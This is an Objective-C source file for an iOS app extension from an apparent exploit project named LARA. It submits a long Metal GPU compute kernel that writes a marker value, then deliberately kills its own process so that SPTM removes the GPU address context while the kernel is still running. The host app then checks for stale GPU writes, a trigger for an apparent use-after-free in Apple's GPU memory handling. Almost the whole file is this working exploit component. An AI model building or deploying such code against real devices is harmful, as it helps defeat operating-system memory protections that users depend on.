// gpuappex: LARA GPU helper packaged as an app extension.
//
// Runs in its own process/task, submits a long AGX compute kernel, completes
// the extension request, and exits.  The task death is the trigger for SPTM's
// UAT context removal; the host app stays in the foreground and looks for
// stale GPU writes afterwards.
//
// Built with -Wl,-e,_NSExtensionMain: the entry point is Foundation's
// NSExtensionMain, which instantiates NSExtensionPrincipalClass.

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <UIKit/UIKit.h>
#include <unistd.h>
#include <string.h>

#define APPEX_MARKER  0x4750554154313301ULL   /* "GPUAT13" */
#define APPEX_THREADS (1u << 20)
#define APPEX_ITERS   200000u

#define APPEX_START   "com.roooot.lara.gpu.appex.start"
#define APPEX_SUBMIT  "com.roooot.lara.gpu.appex.submit"

/* Darwin notifications need no entitlement and cross the sandbox, so the host
   can tell whether this process actually ran and when it submitted. */
static void appex_post(const char *name)
{
    NSString *n = [NSString stringWithUTF8String:name];
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         (__bridge CFStringRef)n, NULL, NULL, true);
}

/* Best effort: the extension may not be allowed to write here. */
static void appex_log(const char *fmt, ...)
{
    va_list ap;
    FILE *f = fopen("/var/mobile/Media/lara_appex.log", "a");
    if (!f) return;
    va_start(ap, fmt);
    vfprintf(f, fmt, ap);
    va_end(ap);
    fputc('\n', f);
    fflush(f);
    fclose(f);
}static NSString *appex_source(void)
{
    return @"#include <metal_stdlib>\n"
            "using namespace metal;\n"
            "kernel void lara_spin(device ulong *out [[buffer(0)]],\n"
            "                      constant ulong &v [[buffer(1)]],\n"
            "                      constant uint &iters [[buffer(2)]],\n"
            "                      uint i [[thread_position_in_grid]]) {\n"
            "  ulong x = (ulong)i + 1u;\n"
            "  for (int phase = 0; phase < 2; phase++) {\n"
            "    for (uint k = 0; k < iters; k++) {\n"
            "      x = x * 6364136223846793005UL + 1442695040888963407UL;\n"
            "    }\n"
            "    out[i] = v;\n"
            "  }\n"
            "}\n";
}

static int appex_submit(void)
{
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        NSError *err = nil;
        id<MTLLibrary> lib;
        id<MTLFunction> fn;
        id<MTLComputePipelineState> pso;
        id<MTLCommandQueue> q;
        id<MTLBuffer> buf;
        id<MTLCommandBuffer> cb;
        id<MTLComputeCommandEncoder> enc;
        uint64_t marker = APPEX_MARKER;
        uint32_t iters = APPEX_ITERS;
        NSUInteger n, tg;

        if (!dev) {
            NSLog(@"lara-appex: no Metal device");
            return -1;
        }
        lib = [dev newLibraryWithSource:appex_source() options:nil error:&err];
        fn = lib ? [lib newFunctionWithName:@"lara_spin"] : nil;
        pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
        q = [dev newCommandQueue];
        buf = [dev newBufferWithLength:(NSUInteger)APPEX_THREADS * sizeof(uint64_t)
                               options:MTLResourceStorageModeShared];
        if (!pso || !q || !buf) {
            NSLog(@"lara-appex: setup failed: %@", err);
            return -1;
        }
        memset(buf.contents, 0, buf.length);

        cb = [q commandBuffer];
        enc = [cb computeCommandEncoder];
        if (!cb || !enc) {
            NSLog(@"lara-appex: no command buffer");
            return -1;
        }
        [enc setComputePipelineState:pso];
        [enc setBuffer:buf offset:0 atIndex:0];
        [enc setBytes:&marker length:sizeof(marker) atIndex:1];
        [enc setBytes:&iters length:sizeof(iters) atIndex:2];
        n = buf.length / sizeof(uint64_t);
        tg = pso.maxTotalThreadsPerThreadgroup;
        if (tg > 64) tg = 64;
        if (!tg) tg = 1;
        [enc dispatchThreads:MTLSizeMake(n, 1, 1) threadsPerThreadgroup:MTLSizeMake(tg, 1, 1)];
        [enc endEncoding];
        [cb commit];

        NSLog(@"lara-appex: submitted %lu threads x %u iters", (unsigned long)n, iters);
        return 0;
    }
}

@interface LaraGPUViewController : UIViewController <NSExtensionRequestHandling>
@end

@implementation LaraGPUViewController

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor blackColor];
}

- (void)beginRequestWithExtensionContext:(NSExtensionContext *)context
{
    int rc;

    appex_log("start pid=%d", getpid());
    appex_post(APPEX_START);

    rc = appex_submit();
    if (rc == 0) {
        appex_log("submitted");
        appex_post(APPEX_SUBMIT);
    } else {
        appex_log("submit failed rc=%d", rc);
    }

    /* Let the command buffer reach the GPU before this task goes away. */
    usleep(150000);

    if (rc != 0) {
        [context completeRequestReturningItems:@[] completionHandler:nil];
        _exit(1);
    }
    [context completeRequestReturningItems:@[] completionHandler:^(BOOL expired) {
        _exit(0);
    }];

    /* If the completion never arrives, leave anyway: the task death is the
       whole point, and the host only needs the GPU job in flight. */
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        _exit(0);
    });
}

@end
